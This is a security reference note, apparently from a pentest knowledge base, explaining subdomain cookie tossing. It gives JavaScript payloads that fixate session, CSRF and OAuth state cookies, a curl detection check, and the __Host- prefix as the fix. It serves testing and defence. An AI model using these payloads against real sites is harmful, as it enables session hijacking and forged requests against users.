# Subdomain Cookie Tossing

Attacker controlling any subdomain sets cookies scoped to parent domain, overriding victim's session cookies, CSRF tokens, or OAuth state. Browsers allow subdomains to set parent-domain cookies via `Domain` attribute; precedence rules cause attacker's cookie to be sent first.

## Browser Cookie Precedence Rules

1. **More-specific path wins** — `Path=/app` sent before `Path=/`
2. **Same path: most recently set wins** — last written takes precedence
3. **Domain scoping** — `Domain=.example.com` sent to all subdomains; no `Domain` = host-only

Server reads first value for given name.

## Attack Scenarios

### Session Fixation

```javascript
// From evil.example.com
document.cookie = "session_id=ATTACKER_KNOWN_SESSION; Domain=.example.com; Path=/; Secure";
```
Victim visits main app → browser sends attacker's session (recently set) → victim operates under attacker's session.

### CSRF Token Fixation

```javascript
document.cookie = "csrf_token=ATTACKER_KNOWN_VALUE; Domain=.example.com; Path=/";
```
Attacker crafts form w/ matching hidden field → double-submit pattern validates (tokens match) → CSRF succeeds.

### OAuth State Parameter Manipulation

```javascript
document.cookie = "oauth_state=ATTACKER_STATE; Domain=.example.com; Path=/";
```
Attacker sets known state, initiates OAuth w/ same state → victim's OAuth callback accepts attacker's code.

## Prerequisites

Any subdomain control:

| Source | Difficulty |
|--------|-----------|
| XSS on any subdomain | Low — single XSS suffices |
| Subdomain takeover (dangling CNAME) | Medium |
| Legitimate low-privilege app | Low |
| Sandbox/CDN serving user content | Medium |

## Detection

```bash
curl -si "https://www.example.com/login" | grep -i "set-cookie"
# Look for: __Host-session=...; Secure; Path=/
# Bare name (session=...; Domain=.example.com) → vulnerable
```

```javascript
// From browser console on evil.example.com:
document.cookie = "test_toss=TOSSED; Domain=.example.com; Path=/"
// Navigate to www.example.com, check Cookie header in Caido
```

## Mitigation — `__Host-` Prefix

```http
Set-Cookie: __Host-session=abc123; Secure; Path=/; HttpOnly
```

`__Host-` requirements:
- `Secure` required
- No `Domain` — host-only
- `Path=/` required

Browsers reject any `__Host-` cookie violating these rules, including from subdomains.

## Key Takeaways

- Single XSS on any subdomain compromises cookie integrity for entire domain
- Double-submit CSRF patterns vulnerable — attacker controls both cookie + form field
- `__Host-` prefix = only reliable mitigation; `Secure` + `HttpOnly` alone don't prevent tossing
- Always check subdomain attack surface (XSS, takeover, user-controlled content) as prerequisite
